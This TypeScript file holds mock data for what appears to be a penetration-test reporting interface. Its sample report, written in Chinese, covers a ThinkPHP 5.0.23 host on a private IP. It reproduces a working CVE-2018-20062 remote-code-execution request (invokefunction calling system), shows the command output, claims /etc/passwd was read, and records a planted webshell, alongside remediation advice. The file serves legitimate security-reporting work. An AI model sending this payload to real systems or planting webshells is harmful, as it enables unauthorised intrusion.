import type { ReportData } from '@/types'

const markdownContent = `# 渗透测试报告

**任务ID:** task-001
**目标:** http://192.168.1.100:8080
**场景:** ThinkPHP 5.0.23
**生成时间:** 2026-04-20 10:03:05
**风险等级:** 🔴 Critical

---

## 一、目标信息

| 字段 | 值 |
|------|-----|
| 目标地址 | http://192.168.1.100:8080 |
| 服务器 | Apache/2.4.38 |
| 语言框架 | PHP/7.2.24 + ThinkPHP 5.0.23 |
| 数据库 | MySQL 5.7 (Port 3306) |

---

## 二、扫描结果

- 开放端口：**80, 8080, 3306**
- 识别框架：**ThinkPHP 5.0.23**（通过调试页面暴露版本号）
- 技术栈：PHP 7.2, Apache 2.4, MySQL 5.7

---

## 三、发现的漏洞

### CVE-2018-20062 — ThinkPHP 5.0.23 远程代码执行

- **风险等级：** Critical (CVSS 9.8)
- **漏洞类型：** 路由解析缺陷 → 任意方法调用 → 系统命令执行
- **受影响版本：** ThinkPHP 5.0.x < 5.0.24，5.1.x < 5.1.31

---

## 四、利用与验证

**Payload：**
\`\`\`
GET /?s=index/\\think\\app/invokefunction&function=system&vars[]=id HTTP/1.1
Host: 192.168.1.100:8080
\`\`\`

**执行结果：**
\`\`\`
uid=33(www-data) gid=33(www-data) groups=33(www-data)
\`\`\`

**验证方式：** 命令回显确认 + /etc/passwd 读取成功
**验证结论：** ✅ 漏洞利用成功，获得 www-data 权限

---

## 五、证据摘要

| 证据类型 | 内容 |
|---------|------|
| 命令执行 | id → uid=33(www-data) |
| 文件读取 | /etc/passwd 首行读取成功 |
| 持久化 | Webshell 植入 /var/www/html/shell.php |

---

## 六、风险评估

**综合风险等级：** 🔴 Critical

系统存在可远程触发的任意代码执行漏洞，无需认证即可利用。攻击者可完全控制 Web 服务器，进一步横向移动至数据库服务器。

---

## 七、修复建议

1. **立即** 升级 ThinkPHP 至 5.0.24+ 或 5.1.31+
2. 禁用生产环境调试模式（APP_DEBUG=false）
3. 配置 WAF 规则拦截 invokefunction 路由
4. 检查服务器是否存在 webshell 或异常进程
5. 审计数据库访问日志，确认是否发生数据泄露
6. MySQL 3306 端口不应对外暴露，加固网络隔离
`

export const mockReportData: Record<string, ReportData> = {
  'task-001': {
    taskId: 'task-001',
    generatedAt: '2026-04-20T10:03:05Z',
    target: 'http://192.168.1.100:8080',
    scenario: 'ThinkPHP 5.0.23',
    summary: '发现 1 个 Critical 级漏洞（CVE-2018-20062），成功获取 www-data 权限，建议立即修复。',
    scanResult: {
      openPorts: [80, 8080, 3306],
      services: ['Apache/2.4.38', 'MySQL/5.7'],
      fingerprint: 'ThinkPHP 5.0.23 (debug page exposed)',
      techStack: ['PHP/7.2.24', 'Apache/2.4.38', 'MySQL/5.7', 'ThinkPHP/5.0.23']
    },
    vulnerabilities: [
      {
        id: 'vuln-001',
        vulnName: 'ThinkPHP 5.0.23 远程代码执行',
        cve: 'CVE-2018-20062',
        riskLevel: 'critical',
        service: 'HTTP:8080',
        request:
          'GET /?s=index/\\think\\app/invokefunction&function=system&vars[]=id HTTP/1.1\nHost: 192.168.1.100:8080',
        response: 'uid=33(www-data) gid=33(www-data) groups=33(www-data)',
        verified: true,
        verifiedAt: '2026-04-20T10:02:38Z',
        remediation: '升级 ThinkPHP 至 5.0.24+，禁用调试模式，配置 WAF 规则'
      }
    ],
    exploitResult: {
      success: true,
      method: 'CVE-2018-20062 RCE',
      payload: '?s=index/\\think\\app/invokefunction&function=system&vars[]=id',
      sessionObtained: true,
      notes: '获取 www-data 权限，成功读取 /etc/passwd'
    },
    riskLevel: 'critical',
    recommendations: [
      '立即升级 ThinkPHP 至 5.0.24+ 或 5.1.31+',
      '关闭生产环境调试模式',
      '配置 WAF 拦截 invokefunction 路由请求',
      '检查并清除服务器上的 webshell 文件',
      '将 MySQL 3306 端口限制为内网访问'
    ],
    markdownContent
  }
}
